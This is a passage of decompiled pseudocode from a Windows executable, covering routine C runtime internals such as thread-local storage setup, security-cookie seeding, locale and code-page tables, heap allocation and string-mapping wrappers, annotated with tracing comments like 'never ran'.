        }
      }
      v26 = v17 + 4;
      *(_BYTE *)v26 |= 64;
      *(int *)v17 = -2;
    }
    else {
      // never ran
      v27 = v17 + 4;
      *(_BYTE *)v27 |= 128;
    }
LABEL_4076b8:
    v16++;
  }
  v14 = -1;
  return v14;
}


int __cdecl sub_4076da(void)
{

  return (int)&byte_410420;
}


int __cdecl sub_407726(void)
{

  return EncodePointer(0);
}


int __cdecl sub_407738(void)
{
  int v1;
  int v2;

  v1 = TlsGetValue(dword_41256c);
  if (v1 != 0) {
    return v1;
  }
  v2 = DecodePointer(dword_519fe4);
  TlsSetValue(dword_41256c, v2);
  return v2;
}


int __cdecl sub_4077a9(int a1, int a2)
{

  // right only while nothing it calls raises an exception: what it does then is not written
  GetModuleHandleW(&byte_40ee00);
  *(int *)(a1 + 92) = (int)&byte_40ed60;
  *(int *)(a1 + 8) = 0;
  *(int *)(a1 + 20) = 1;
  *(int *)(a1 + 112) = 1;
  *(_BYTE *)(a1 + 200) = 'C';
  *(_BYTE *)(a1 + 331) = 'C';
  *(int *)(a1 + 104) = (int)&byte_4126c8;
  sub_407db7(13);
  InterlockedIncrement(*(int *)(a1 + 104));
  sub_40784b();
  sub_407db7(12);
  *(int *)(a1 + 108) = a2;
  if (a2 == 0) {
    *(int *)(a1 + 108) = dword_412e30;
  }
  sub_409925();
  return sub_407854();
}


int __cdecl sub_40784b(void)
{

  return sub_407cde(13);
}


int __cdecl sub_407854(void)
{

  return sub_407cde(12);
}


int __cdecl sub_40785d(void)
{
  int v1;
  int v2;
  int v3;
  int v4;
  int v5;
  int v6;
  int v7;
  int thread_id;

  v1 = GetLastError();
  v2 = dword_412568;
  v3 = sub_407738();
  v4 = (int)(*(unsigned __int64 (__fastcall *)(int, int, int))v3)(0, 0, v2);
  if (v4 == 0) {
    // never ran
    v4 = sub_4087ce(1, 532);
    if (v4 != 0) {
      v5 = dword_412568;
      v6 = DecodePointer(dword_519fe8);
      v7 = (int)(*(unsigned __int64 (__fastcall *)(int, int, int, int))v6)(0, 0, v5, v4);
      if (v7 == 0) {
        sub_403258(v4);
        v4 = 0;
      }
      else {
        sub_4077a9(v4, 0);
        thread_id = GetCurrentThreadId();
        *(int *)(v4 + 4) = -1;
        *(int *)v4 = thread_id;
      }
    }
  }
  SetLastError(v1);
  return v4;
}


int __cdecl sub_4078d6(void)
{
  int v1;

  v1 = sub_40785d();
  if (v1 != 0) {
    return v1;
  }
  sub_402cd7(16);
  return v1;
}


int __cdecl sub_407a1f(void)
{
  int module;
  int procedure_address;
  int procedure_address2;
  int procedure_address3;
  int procedure_address4;
  int v6;
  int v7;
  int v8;
  int v9;
  int v10;
  int v11;
  int v12;
  int v13;
  int v14;
  int v15;
  int v16;
  int v17;
  int v18;
  int v19;
  int thread_id;

  module = GetModuleHandleW(&byte_40ee00);
  if (module != 0) {
    procedure_address = GetProcAddress(module,"FlsAlloc");
    dword_519fe0 = procedure_address;
    procedure_address2 = GetProcAddress(module,"FlsGetValue");
    dword_519fe4 = procedure_address2;
    procedure_address3 = GetProcAddress(module,"FlsSetValue");
    dword_519fe8 = procedure_address3;
    procedure_address4 = GetProcAddress(module,"FlsFree");
    v6 = dword_40e0bc;
    dword_519fec = procedure_address4;
    if (dword_519fe0 == 0 || (dword_519fe4 == 0 || (dword_519fe8 == 0 || procedure_address4 == 0))) {
      // never ran
      dword_519fe4 = dword_40e0b8;
      dword_519fe0 = (int)sub_40772f;
      dword_519fe8 = v6;
      dword_519fec = dword_40e0c0;
    }
    v7 = TlsAlloc();
    dword_41256c = v7;
    if (v7 != -1) {
      v8 = TlsSetValue(v7, dword_519fe4);
      if (v8 != 0) {
        sub_402a5f();
        v9 = EncodePointer(dword_519fe0);
        dword_519fe0 = v9;
        v10 = EncodePointer(dword_519fe4);
        dword_519fe4 = v10;
        v11 = EncodePointer(dword_519fe8);
        dword_519fe8 = v11;
        v12 = EncodePointer(dword_519fec);
        dword_519fec = v12;
        v13 = sub_407c3d();
        if (v13 != 0) {
          v14 = DecodePointer(dword_519fe0);
          v15 = (int)(*(unsigned __int64 (__fastcall *)(int, int, int))v14)(0, 0, sub_4078f0);
          dword_412568 = v15;
          if (v15 != -1) {
            v16 = sub_4087ce(1, 532);
            if (v16 != 0) {
              v17 = dword_412568;
              v18 = DecodePointer(dword_519fe8);
              v19 = (int)(*(unsigned __int64 (__fastcall *)(int, int, int, int))v18)(0, 0, v17, v16);
              if (v19 != 0) {
                sub_4077a9(v16, 0);
                thread_id = GetCurrentThreadId();
                *(int *)(v16 + 4) = -1;
                *(int *)v16 = thread_id;
                return 1;
              }
            }
          }
        }
        sub_40776c();
      }
    }
    return 0;
  }
  sub_40776c();
  return 0;
}


int __cdecl sub_407b9a(void)
{
  unsigned int v1;
  unsigned int v2;
  unsigned int v3;
  unsigned int process_id;
  unsigned int thread_id;
  unsigned int v6;
  unsigned int v7;
  unsigned int v8;
  unsigned int v9;
  int v10;
  int var_14 [2];
  int var_C_2 [2];

  v1 = (*(_DWORD *)&dword_41203c);
  var_C_2[0] = 0;
  var_C_2[1] = 0;
  if (v1 == -0x44bf19b2 || (v1 & 0xffff0000U) == 0) {
    GetSystemTimeAsFileTime(var_C_2);
    v2 = (unsigned int)var_C_2[1];
    v3 = (unsigned int)var_C_2[0];
    process_id = GetCurrentProcessId();
    thread_id = GetCurrentThreadId();
    v6 = GetTickCount();
    v7 = v2 ^ v3 ^ process_id ^ thread_id ^ v6;
    QueryPerformanceCounter(var_14);
    v8 = (unsigned int)var_14[1] ^ (unsigned int)var_14[0];
    v9 = v7 ^ v8;
    if (v9 != -0x44bf19b2) {
      // never ran
      if ((v9 & 0xffff0000U) == 0) {
        v8 = (v9 | 0x4711) << 16;
        v9 |= v8;
      }
    }
    else {
      // never ran
      v9 = 0xbb40e64fU;
    }
    (*(_DWORD *)&dword_41203c) = v9;
    dword_412040 = ~v9;
    return v8;
  }
  v10 = ~(int)v1;
  dword_412040 = v10;
  return v10;
}


int __cdecl sub_407c3d(void)
{
  int v1;
  int v2;
  int v3;

  v1 = (int)&byte_519ff0;
  for (v2 = 0; v2 < 36; v2++) {
    if (*(int *)(v2 * 8 + (int)&unk_412574) == 1) {
      *(int *)(v2 * 8 + (int)&dword_412570) = v1;
      v3 = InitializeCriticalSectionAndSpinCount(v1, 4000);
      if (v3 == 0) {
        *(int *)(v2 * 8 + (int)&dword_412570) = 0;
        return 0;
      }
      v1 += 24;
    }
  }
  return 1;
}


int __cdecl sub_407cde(int a1)
{

  return LeaveCriticalSection(*(int *)(a1 * 8 + (int)&dword_412570));
}


int __cdecl sub_407db7(int a1)
{
  int v1;
  int v2;

  v1 = a1 * 8 + (int)&dword_412570;
  if (*(int *)v1 == 0) {
    // never ran
    v2 = sub_407cf5(a1);
    if (v2 == 0) {
      sub_402cd7(17);
    }
  }
  return EnterCriticalSection(*(int *)v1);
}


int __cdecl sub_407e23(void)
{
  int v1;

  v1 = EncodePointer(sub_407dea);
  dword_51a140 = v1;
  return v1;
}


int __cdecl sub_407e34(int a1)
{

  dword_51a144 = a1;
  dword_51a148 = a1;
  dword_51a14c = a1;
  dword_51a150 = a1;
  return a1;
}


int __cdecl sub_408039(int a1)
{

  dword_51a158 = a1;
  return a1;
}


int __cdecl sub_408048(int a1)
{

  dword_51a15c = a1;
  return a1;
}


int __cdecl sub_408057(void)
{
  unsigned int v1;
  int v2;

  for (v1 = 0; v1 < 40; v1 += 4) {
    v2 = EncodePointer(*(int *)(v1 + (int)&off_412690));
    *(int *)(v1 + (int)&off_412690) = v2;
  }
  return v2;
}


int __cdecl sub_4081d0(unsigned int a1)
{
  unsigned int v1;
  int v2;
  unsigned int v3;
  unsigned int v4;

  v1 = a1;
  if ((a1 & 3) != 0) {
    while ((v1 & 3) != 0) {
      v2 = (int)v1 + 1;
      if (*(_BYTE *)v1 == 0) {
        return v2 - 1 - a1;
      }
      v1 = v2;
    }
  }
  while (true) {
    v3 = *(_DWORD *)v1;
    v2 = (int)v1 + 4;
    if (((v3 ^ v3 + 0x7efefeff) & 0x81010100U) == -0x7efeff00) {
      v1 = v2;
    }
    else {
      v4 = *(_DWORD *)v1;
      if ((unsigned __int8)v4 == 0) {
        return v1 - a1;
      }
      if ((unsigned __int8)(v4 >> 8) == 0) {
        return v1 + 1 - a1;
      }
      if ((v4 & 0xff0000) == 0) {
        return v1 + 2 - a1;
      }
      v1 = v2;
      if ((v4 & 0xff000000U) == 0) {
        break;
      }
    }
  }
  return v2 - 1 - a1;
}


int __cdecl sub_408789(int a1)
{
  unsigned int v1;
  int v2;

  v1 = 0;
  while (true) {
    v2 = sub_401c2b(a1);
    if (v2 != 0 || dword_51a174 == 0) {
      break;
    }
    Sleep(v1);
    v1 += 1000;
    if (v1 > (unsigned int)dword_51a174) {
      return v2;
    }
    if (v1 == -1) {
      return v2;
    }
  }
  return v2;
}


int __cdecl sub_4087ce(int a1, int a2)
{
  unsigned int v1;
  int v2;

  v1 = 0;
  while (true) {
    v2 = sub_40b8cd(a1, a2, 0);
    if (v2 != 0 || dword_51a174 == 0) {
      break;
    }
    Sleep(v1);
    v1 += 1000;
    if (v1 > (unsigned int)dword_51a174) {
      return v2;
    }
    if (v1 == -1) {
      return v2;
    }
  }
  return v2;
}


int __cdecl sub_408f21(int a1, int a2, int a3)
{
  int v1;
  unsigned __int8 v2;
  int v3;
  unsigned __int8 v4;
  int v5;

  if (a1 != 0 && a2 != 0) {
    if (a3 != 0) {
      v1 = a1 - a3;
      while (a2 != 0) {
        v2 = *(_BYTE *)a3;
        *(_BYTE *)(v1 + a3) = v2;
        if (v2 == 0) {
          break;
        }
        a3++;
        a2--;
      }
      if (a2 != 0) {
        return 0;
      }
      *(_BYTE *)a1 = 0;
      v3 = sub_402f63();
      *(int *)v3 = 34;
      v4 = 34;
      sub_403248();
      return v4;
    }
    *(_BYTE *)a1 = 0;
  }
  v5 = sub_402f63();
  *(int *)v5 = 22;
  v4 = 22;
  sub_403248();
  return v4;
}


int __cdecl sub_408f80(int a1, int a2, unsigned int a3, int a4)
{
  typedef struct {
    unsigned __int8 unknown_0[4];
    int f_4;
    int f_8;
    unsigned __int8 f_c;
    unsigned __int8 unknown_d[3];
  } LocalFrame;
  int v1;
  int v2;
  int v3;
  int v4;
  int v5;
  int v6;
  int v7;
  int v8;
  int v9;
  LocalFrame frame;

  sub_403bbb(&frame, 0, a4);
  if (a3 != 0) {
    if (a1 != 0 && a2 != 0) {
      if (a3 < 0x80000000U) {
        v1 = frame.f_4;
        if (*(int *)(v1 + 8) != 0) {
          // never ran
          v2 = sub_40bebd(&frame,*(int *)(v1 + 12), 4097, a1, a3, a2, a3,*(int *)(v1 + 4));
          if (v2 == 0) {
            goto LABEL_40903b;
          }
          v3 = v2 - 2;
        }
        else {
          v3 = sub_40beff(a1, a2, a3, a4);
        }
        if (frame.f_c == 0) {
          return v3;
        }
        v4 = frame.f_8 + 112;
        *(int *)v4 &= 0xfffffffdU;
        return v3;
      }
      v5 = sub_402f63();
      *(int *)v5 = 22;
      sub_403248();
LABEL_40903b:
      if (frame.f_c != 0) {
        // never ran
        v6 = frame.f_8 + 112;
        *(int *)v6 &= 0xfffffffdU;
      }
      v3 = 0x7fffffff;
      return v3;
    }
    v7 = sub_402f63();
    *(int *)v7 = 22;
    sub_403248();
    if (frame.f_c != 0) {
      // never ran
      v8 = frame.f_8 + 112;
      *(int *)v8 &= 0xfffffffdU;
    }
    return 0x7fffffff;
  }
  if (frame.f_c != 0) {
    // never ran
    v9 = frame.f_8 + 112;
    *(int *)v9 &= 0xfffffffdU;
  }
  return 0;
}


int __cdecl sub_40905e(int a1, int a2, int a3)
{

  return sub_408f80(a1, a2, a3, 0);
}


int __cdecl sub_4092d4(int a1)
{
  int v1;
  unsigned int index;
  int v3;
  int v4;
  unsigned __int8 v5;
  int v6;
  unsigned int index2;
  unsigned __int8 v8;
  int v9;
  unsigned __int8 v10;
  unsigned int index3;
  unsigned __int16 v12;
  int v13;
  unsigned __int8 v14;
  int v15;
  unsigned __int8 var_51C [7];
  _BYTE var_515 [1293];

  v1 = GetCPInfo(*(int *)(a1 + 4), var_51C);
  if (v1 == 0) {
    for (index = 0; index < 256; index++) {
      // never ran
      v3 = a1 + (int)index + 285;
      if (index < 65 || index > 90) {
        if (index < 97 || index > 122) {
          *(_BYTE *)v3 = 0;
          goto LABEL_409451;
        }
        v4 = a1 + (int)index + 29;
        *(_BYTE *)v4 |= 32;
        v5 = (unsigned __int8)(index - 32);
      }
      else {
        v6 = a1 + (int)index + 29;
        *(_BYTE *)v6 |= 16;
        v5 = (unsigned __int8)(index + 32);
      }
      *(_BYTE *)v3 = v5;
LABEL_409451:
      ;
    }
    return a1 + index + 284;
  }
  for (index2 = 0; index2 < 256; index2++) {
    *(_BYTE *)((int)var_515 + index2 + 1037) = (unsigned __int8)index2;
  }
  v8 = var_51C[6];
  *(_BYTE *)((int)var_515 + 0x40d) = ' ';
  v9 = (int)var_515;
  while (v8 != 0) {
    // never ran
    v10 = *(_BYTE *)v9;
    if (v10 >= v8) {
      sub_406850((int)var_515 + (unsigned int)v8 + 1037, 32,(unsigned int)v10 - (unsigned int)v8 + 1);
    }
    v8 = *(_BYTE *)(v9 + 1);
    v9 += 2;
  }
  sub_40c5f1(0, 1,(int)var_515 + 0x40d, 256,(int)var_515 + 0xd,*(int *)(a1 + 4),*(int *)(a1 + 12), 0);
  sub_40c4c4(0,*(int *)(a1 + 12), 256,(int)var_515 + 0x40d, 256,(int)var_515 + 0x30d, 256,*(int *)(a1 + 4), 0);
  sub_40c4c4(0,*(int *)(a1 + 12), 512,(int)var_515 + 0x40d, 256,(int)var_515 + 0x20d, 256,*(int *)(a1 + 4), 0);
  for (index3 = 0; index3 < 256; index3++) {
    v12 = *(_WORD *)((int)var_515 + index3 * 2 + 13);
    if ((unsigned __int16)(v12 & 1) == 0) {
      if ((unsigned __int16)(v12 & 2) == 0) {
        *(_BYTE *)(a1 + index3 + 285) = 0;
        goto LABEL_4093fd;
      }
      v13 = a1 + (int)index3 + 29;
      *(_BYTE *)v13 |= 32;
      v14 = *(_BYTE *)((int)var_515 + index3 + 525);
    }
    else {
      v15 = a1 + (int)index3 + 29;
      *(_BYTE *)v15 |= 16;
      v14 = *(_BYTE *)((int)var_515 + index3 + 781);
    }
    *(_BYTE *)(a1 + index3 + 285) = v14;
LABEL_4093fd:
    ;
  }
  return index3;
}


int __cdecl sub_409464(void)
{
  int v1;
  int v2;
  int v3;

  // right only while nothing it calls raises an exception: what it does then is not written
  v1 = sub_4078d6();
  if ((*(int *)(v1 + 112) & unk_412be8) == 0 || *(int *)(v1 + 108) == 0) {
    sub_407db7(13);
    v2 = *(int *)(v1 + 104);
    if (v2 != dword_412af0) {
      // never ran
      if (v2 != 0) {
        v3 = InterlockedDecrement(v2);
        if (v3 == 0 && v2 != (int)&byte_4126c8) {
          sub_403258(v2);
        }
      }
      *(int *)(v1 + 104) = dword_412af0;
      v2 = dword_412af0;
      InterlockedIncrement(v2);
    }
    sub_4094ff();
  }
  else {
    // never ran
    v2 = *(int *)(v1 + 104);
  }
  if (v2 != 0) {
    return v2;
  }
  sub_402cd7(32);
  return v2;
}


int __cdecl sub_4094ff(void)
{

  return sub_407cde(13);
}


int __cdecl sub_409508(int a1)
{
  typedef struct {
    int f_0;
    unsigned __int8 unknown_4[4];
    int f_8;
    unsigned __int8 f_c;
  } LocalFrame;
  int v1;
  int code_page;
  int v3;
  LocalFrame frame;

  sub_403bbb(&frame, 0, 0);
  dword_51a178 = 0;
  if (a1 != -2) {
    if (a1 != -3) {
      if (a1 != -4) {
        if (frame.f_c != 0) {
          v1 = frame.f_8 + 112;
          *(int *)v1 &= 0xfffffffdU;
        }
        return a1;
      }
      code_page = *(int *)(frame.f_0 + 4);
      dword_51a178 = 1;
    }
    else {
      dword_51a178 = 1;
      code_page = GetACP();
    }
  }
  else {
    // never ran
    dword_51a178 = 1;
    code_page = GetOEMCP();
  }
  if (frame.f_c == 0) {
    return code_page;
  }
  v3 = frame.f_8 + 112;
  *(int *)v3 &= 0xfffffffdU;
  return code_page;
}


int __cdecl sub_409584(int a1, int a2)
{
  int v1;
  unsigned int v2;
  int v3;
  int v4;
  int v5;
  unsigned int v6;
  int v7;
  unsigned int v8;
  int v9;
  int v10;
  int v11;
  int v12;
  int v13;
  int v14;
  int v15;
  int v16;
  int v17;
  unsigned __int8 v18;
  unsigned int v19;
  unsigned int v20;
  int v21;
  int v22;
  int v23;
  int v24;
  int var_1C;
  _BYTE var_16 [14];

  v1 = sub_409508(a1);
  if (v1 != 0) {
    v2 = 0;
    v3 = 0;
    while (v2 < 240) {
      if (*(int *)(v2 + (int)&byte_412af8) == v1) {
        // never ran
        sub_406850(a2 + 28, 0, 257);
        v4 = v3 * 48;
        v5 = v4 + (int)&unk_412b08;
        v6 = 0;
        while (v6 < 4) {
          v7 = v5;
          while (true) {
            if (*(_BYTE *)v7 == 0 || *(_BYTE *)(v7 + 1) == 0) {
              v5 += 8;
              v6++;
              break;
            }
            for (v8 = *(_BYTE *)v7; v8 <= *(_BYTE *)(v7 + 1); v8++) {
              v9 = a2 + (int)v8 + 29;
              *(_BYTE *)v9 |= *(_BYTE *)(v6 + (int)&byte_412af4);
            }
            v7 += 2;
          }
        }
        *(int *)(a2 + 4) = v1;
        *(int *)(a2 + 8) = 1;
        v10 = sub_409241(v1);
        *(int *)(a2 + 12) = v10;
        v11 = v4 + (int)&unk_412afc;
        v12 = a2 + 16;
        v13 = 6;
        while (true) {
          if (v13 == 0) {
            goto LABEL_4096f6;
          }
          *(_WORD *)v12 = *(_WORD *)v11;
          v11 += 2;
          v12 += 2;
          v13--;
        }
      }
      else {
        v2 += 48;
        v3++;
      }
    }
    if (v1 != 65000 && v1 != 65001) {
      v14 = IsValidCodePage((unsigned int)(unsigned __int16)v1);
      if (v14 != 0) {
        v15 = GetCPInfo(v1,&var_1C);
        if (v15 != 0) {
          sub_406850(a2 + 28, 0, 257);
          *(int *)(a2 + 4) = v1;
          *(int *)(a2 + 12) = 0;
          v16 = var_1C;
          if (v16 == 0 || v16 == 1) {
            *(int *)(a2 + 8) = 0;
          }
          else {
            // never ran
            v17 = (int)var_16 + 1;
            while (*(_BYTE *)(v17 - 1) != 0) {
              v18 = *(_BYTE *)v17;
              if (v18 == 0) {
                break;
              }
              v19 = v18;
              v20 = *(_BYTE *)(v17 - 1);
              while (true) {
                if (v20 > v19) {
                  v17 += 2;
                  break;
                }
                v21 = a2 + (int)v20 + 29;
                *(_BYTE *)v21 |= 4;
                v20++;
              }
            }
            v22 = a2 + 30;
            v23 = 254;
            while (true) {
              if (v23 == 0) {
                v24 = sub_409241(*(int *)(a2 + 4));
                *(int *)(a2 + 12) = v24;
                *(int *)(a2 + 8) = 1;
                break;
              }
              *(_BYTE *)v22 |= 8;
              v22++;
              v23--;
            }
          }
          *(int *)(a2 + 16) = 0;
          *(int *)(a2 + 20) = 0;
          *(int *)(a2 + 24) = 0;
          goto LABEL_4096f6;
        }
        if (dword_51a178 != 0) {
          sub_409270(a2);
          return 0;
        }
      }
    }
    return -1;
LABEL_4096f6:
    sub_4092d4(a2);
    return 0;
  }
  sub_409270(a2);
  return 0;
}

// 0x976d not written: a function that opens the stack and does not come back after its call


int __cdecl sub_4098ce(void)
{

  return sub_407cde(13);
}


int __cdecl sub_409907(void)
{

  if (dword_51b330 != 0) {
    return 0;
  }
  sub_40976d();
  dword_51b330 = 1;
  return 0;
}

// 0x9925 not written: a call through an address, with a stack whose size is computed


void __cdecl sub_40ab75(int a1, int a2, int a3)
{

  dword_412e48 = a3;
  dword_412e44 = a1;
  dword_412e4c[0] = a2;
  return;
}


int __cdecl sub_40b618(void)
{
  int v1;
  int v2;

  v1 = sub_4078d6();
  v2 = *(int *)(v1 + 108);
  if (v2 != dword_412e30 && (*(int *)(v1 + 112) & unk_412be8) == 0) {
    // never ran
    v2 = sub_409be5();
  }
  return *(int *)(v2 + 4);
}


__int64 __stdcall sub_40b640(unsigned int a1, unsigned int a2, unsigned int a3, unsigned int a4)
{
  __int64 v1;

  if ((a4 | a2) == 0) {
    // never ran
    return (unsigned __int64)a1 * (unsigned __int64)a3;
  }
  v1 = (__int64)CONCAT44((unsigned int)((unsigned __int64)a1 * (unsigned __int64)a3 >> 32) + (a2 * a3 + a1 * a4), a1 * a3);
  return v1;
}


int __cdecl sub_40b79e(int a1)
{
  int v1;

  if (a1 != 0) {
    return HeapSize(dword_519e00, 0, a1);
  }
  v1 = sub_402f63();
  *(int *)v1 = 22;
  sub_403248();
  return -1;
}


int __cdecl sub_40b7d1(int a1, unsigned __int8 a2, unsigned int a3, unsigned __int8 a4)
{
  typedef struct {
    int f_0;
    int f_4;
    int f_8;
    unsigned __int8 f_c;
  } LocalFrame;
  int v1;
  int v2;
  LocalFrame frame;

  sub_403bbb(&frame, 0, a1);
  if ((unsigned __int8)(*(_BYTE *)(frame.f_4 + (unsigned int)a2 + 29) & a4) == 0) {
    if (a3 == 0) {
      v1 = 0;
      goto LABEL_40b815;
    }
    v1 = *(_WORD *)(*(int *)(frame.f_0 + 200) + (unsigned int)a2 * 2) & (int)a3;
    if (v1 == 0) {
      goto LABEL_40b815;
    }
  }
  v1 = 1;
LABEL_40b815:
  if (frame.f_c == 0) {
    return v1;
  }
  v2 = frame.f_8 + 112;
  *(int *)v2 &= 0xfffffffdU;
  return v1;
}


int __cdecl sub_40b824(unsigned __int8 a1)
{

  return sub_40b7d1(0, a1, 0, 4);
}


void __cdecl sub_40b86f(int a1)
{
  int v1;

  if (a1 == 0) {
    return;
  }
  v1 = a1 - 8;
  if (*(int *)v1 != 56797) {
    return;
  }
  sub_403258(v1);
  return;
}


int __cdecl sub_40b8cd(unsigned int a1, unsigned int a2, int a3)
{
  unsigned int v1;
  int v2;
  int v3;
  int v4;

  if (a1 == 0 || a2 <= 0xffffffe0U / a1) {
    v1 = a1 * a2;
    if (v1 == 0) {
      // never ran
      v1 = 1;
    }
    while (true) {
      if (v1 > 0xffffffe0U) {
        v2 = 0;
      }
      else {
        v2 = HeapAlloc(dword_519e00, 8, v1);
        if (v2 != 0) {
          return v2;
        }
      }
      if (dword_519e08 == 0) {
        break;
      }
      v3 = sub_402fbb(v1);
      if (v3 == 0) {
        if (a3 != 0) {
          // never ran
          *(int *)a3 = 12;
        }
        return 0;
      }
    }
    if (a3 == 0) {
      return v2;
    }
    *(int *)a3 = 12;
    return v2;
  }
  v4 = sub_402f63();
  *(int *)v4 = 12;
  return 0;
}


int __cdecl sub_40beff(int a1, int a2, unsigned int a3, int a4)
{
  typedef struct {
    int f_0;
    unsigned __int8 unknown_4[4];
    int f_8;
    unsigned __int8 f_c;
    unsigned __int8 unknown_d[3];
  } LocalFrame;
  int v1;
  int v2;
  int v3;
  int v4;
  int v5;
  int v6;
  int v7;
  int v8;
  int v9;
  int v10;
  int v11;
  LocalFrame frame;

  sub_403bbb(&frame, 0, a4);
  if (a3 != 0) {
    if (a1 != 0 && a2 != 0) {
      if (a3 < 0x80000000U) {
        v1 = frame.f_0;
        v2 = *(int *)(v1 + 16);
        if (v2 != 0) {
          // never ran
          v3 = sub_40bebd(&frame, v2, 4097, a1, a3, a2, a3,*(int *)(v1 + 8));
          if (v3 == 0) {
            v4 = sub_402f63();
            *(int *)v4 = 22;
            goto LABEL_40bfc6;
          }
          v5 = v3 - 2;
        }
        else {
          v5 = sub_40d62f(a1, a2, a3,&frame);
        }
        if (frame.f_c == 0) {
          return v5;
        }
        v6 = frame.f_8 + 112;
        *(int *)v6 &= 0xfffffffdU;
        return v5;
      }
      v7 = sub_402f63();
      *(int *)v7 = 22;
      sub_403248();
LABEL_40bfc6:
      if (frame.f_c != 0) {
        // never ran
        v8 = frame.f_8 + 112;
        *(int *)v8 &= 0xfffffffdU;
      }
      v5 = 0x7fffffff;
      return v5;
    }
    v9 = sub_402f63();
    *(int *)v9 = 22;
    sub_403248();
    if (frame.f_c != 0) {
      // never ran
      v10 = frame.f_8 + 112;
      *(int *)v10 &= 0xfffffffdU;
    }
    return 0x7fffffff;
  }
  if (frame.f_c != 0) {
    // never ran
    v11 = frame.f_8 + 112;
    *(int *)v11 &= 0xfffffffdU;
  }
  return 0;
}


int __cdecl sub_40c2dd(int a1, int a2, unsigned int a3, int a4, int a5, int a6, int a7, unsigned int a8, int a9)
{
  typedef struct {
    unsigned __int8 unknown_0[2086];
    int f_826;
    int f_82a;
    int f_82e;
    int f_832;
    int f_836;
    int f_83a;
  } LocalFrame;
  int v1;
  int v2;
  int v3;
  int v4;
  int v5;
  unsigned int v6;
  unsigned int v7;
  int v8;
  unsigned int v9;
  int v10;
  unsigned int v11;
  int length;
  int v13;
  __int64 v14;
  unsigned int v15;
  int v16;
  int v17;
  int v18;
  LocalFrame frame;

  if (a5 >= 1) {
    v1 = a5;
    v2 = a4;
    while (v1 != 0) {
      v1--;
      if (*(_BYTE *)v2 == 0) {
        goto LABEL_40c30d;
      }
      v2++;
    }
    v1 = -1;
LABEL_40c30d:
    v3 = a5 - v1;
    v4 = v3 - 1;
    if (a5 > v4) {
      v4 = v3;
    }
    a5 = v4;
  }
  if (a8 == 0) {
    // never ran
    a8 = *(int *)(*(int *)a1 + 4);
  }
  frame.f_83a = 0;
  *(__int64 *)((int)&frame + 0x832) = (unsigned int)a5;
  frame.f_82e = a4;
  v5 = (a9 != 0) * 8 + 1;
  frame.f_82a = v5;
  frame.f_826 = a8;
  v6 = MultiByteToWideChar(a8, v5, a4, frame.f_832, frame.f_836, 0);
  if (v6 != 0) {
    if ((int)v6 >= 1) {
      frame.f_83a = -32;
      v7 = 0xffffffe0U / v6;
      if (v7 >= 2) {
        v8 = (int)v6 * 2;
        v9 = (unsigned int)v8 + 8;
        if (v9 > 1024) {
          frame.f_83a = v9;
          v10 = sub_401c2b(v9);
          if (v10 == 0) {
            v11 = (int)&frame + 0x83e;
            goto LABEL_40c3a0;
          }
          *(int *)v10 = 56797;
          v11 = (int)&frame + 0x83e;
        }
        else {
          v11 = (unsigned int)&frame + 0x83e - v9 & 0xfffffff0U;
          if (v11 == 0) {
            v10 = v11;
            goto LABEL_40c3a0;
          }
          *(int *)v11 = 52428;
          v10 = v11;
        }
        v10 += 8;
LABEL_40c3a0:
        goto LABEL_40c3a8;
      }
    }
    v11 = (int)&frame + 0x83e;
    v10 = 0;
LABEL_40c3a8:
    if (v10 != 0) {
      *(_DWORD *)(v11 - 4) = v6;
      *(int *)(v11 - 8) = v10;
      *(int *)(v11 - 12) = a5;
      *(int *)(v11 - 16) = a4;
      *(int *)(v11 - 20) = 1;
      *(_DWORD *)(v11 - 24) = a8;
      length = MultiByteToWideChar(a8, 1, a4, a5, v10, v6);
      if (length == 0) {
        v13 = 0;
      }
      else {
        *(int *)(v11 - 4) = 0;
        v14 = v6;
        *(__int64 *)(v11 - 12) = v14;
        *(int *)(v11 - 16) = v10;
        *(_DWORD *)(v11 - 20) = a3;
        *(int *)(v11 - 24) = a2;
        v13 = LCMapStringW(a2, a3, v10,*(int *)(v11 - 12),*(int *)(v11 - 8), 0);
        if (v13 != 0) {
          if ((a3 & 0x400) == 0) {
            if (v13 >= 1) {
              *(int *)(v11 - 4) = -32;
              if (0xffffffe0U / (unsigned int)v13 >= 2) {
                v15 = (unsigned int)v13 * 2 + 8;
                if (v15 > 1024) {
                  // never ran
                  *(_DWORD *)(v11 - 4) = v15;
                  v16 = sub_401c2b(v15);
                  if (v16 != 0) {
                    *(int *)v16 = 56797;
                    v16 += 8;
                  }
                  goto LABEL_40c463;
                }
                v11 = v11 - v15 & 0xfffffff0U;
                if (v11 == 0) {
                  *(int *)(v11 - 4) = v10;
                  sub_40b86f(v10);
                  return v13;
                }
                *(int *)v11 = 52428;
                v16 = v11 + 8;
                goto LABEL_40c463;
              }
            }
            v16 = 0;
LABEL_40c463:
            if (v16 != 0) {
              *(int *)(v11 - 4) = v13;
              *(int *)(v11 - 8) = v16;
              *(_DWORD *)(v11 - 12) = v6;
              *(int *)(v11 - 16) = v10;
              *(_DWORD *)(v11 - 20) = a3;
              *(int *)(v11 - 24) = a2;
              v17 = LCMapStringW(a2, a3, v10, v6, v16, v13);
              if (v17 != 0) {
                *(int *)(v11 - 4) = 0;
                *(int *)(v11 - 8) = 0;
                if (a7 != 0) {
                  *(int *)(v11 - 12) = a7;
                  v18 = (int)v11 - 16;
                  *(int *)v18 = a6;
                }
                else {
                  // never ran
                  *(int *)(v11 - 12) = 0;
                  v18 = (int)v11 - 16;
                  *(int *)v18 = 0;
                }
                *(int *)(v18 - 4) = v13;
                *(int *)(v18 - 8) = v16;
                *(__int64 *)(v18 - 16) = a8;
                v13 = WideCharToMultiByte(*(int *)(v18 - 16),*(int *)(v18 - 12), v16, v13,*(int *)v18,*(int *)(v18 + 4),*(int *)(v18 + 8),*(int *)(v18 + 12));
                v11 = v18 + 16;
              }
              *(int *)(v11 - 4) = v16;
              sub_40b86f(v16);
            }
          }
          else {
            // never ran
            if (a7 != 0 && a7 >= v13) {
              *(int *)(v11 - 4) = a7;
              *(int *)(v11 - 8) = a6;
              *(_DWORD *)(v11 - 12) = v6;
              *(int *)(v11 - 16) = v10;
              *(_DWORD *)(v11 - 20) = a3;
              *(int *)(v11 - 24) = a2;
              LCMapStringW(a2, a3, v10, v6, a6, a7);
            }
          }
        }
      }
      *(int *)(v11 - 4) = v10;
      sub_40b86f(v10);
      return v13;
    }
  }
  return 0;
}


int __cdecl sub_40c4c4(int a1, int a2, int a3, int a4, int a5, int a6, int a7, int a8, int a9)
{
  typedef struct {
    unsigned __int8 unknown_0[8];
    int f_8;
    unsigned __int8 f_c;
    unsigned __int8 unknown_d[3];
  } LocalFrame;
  int v1;
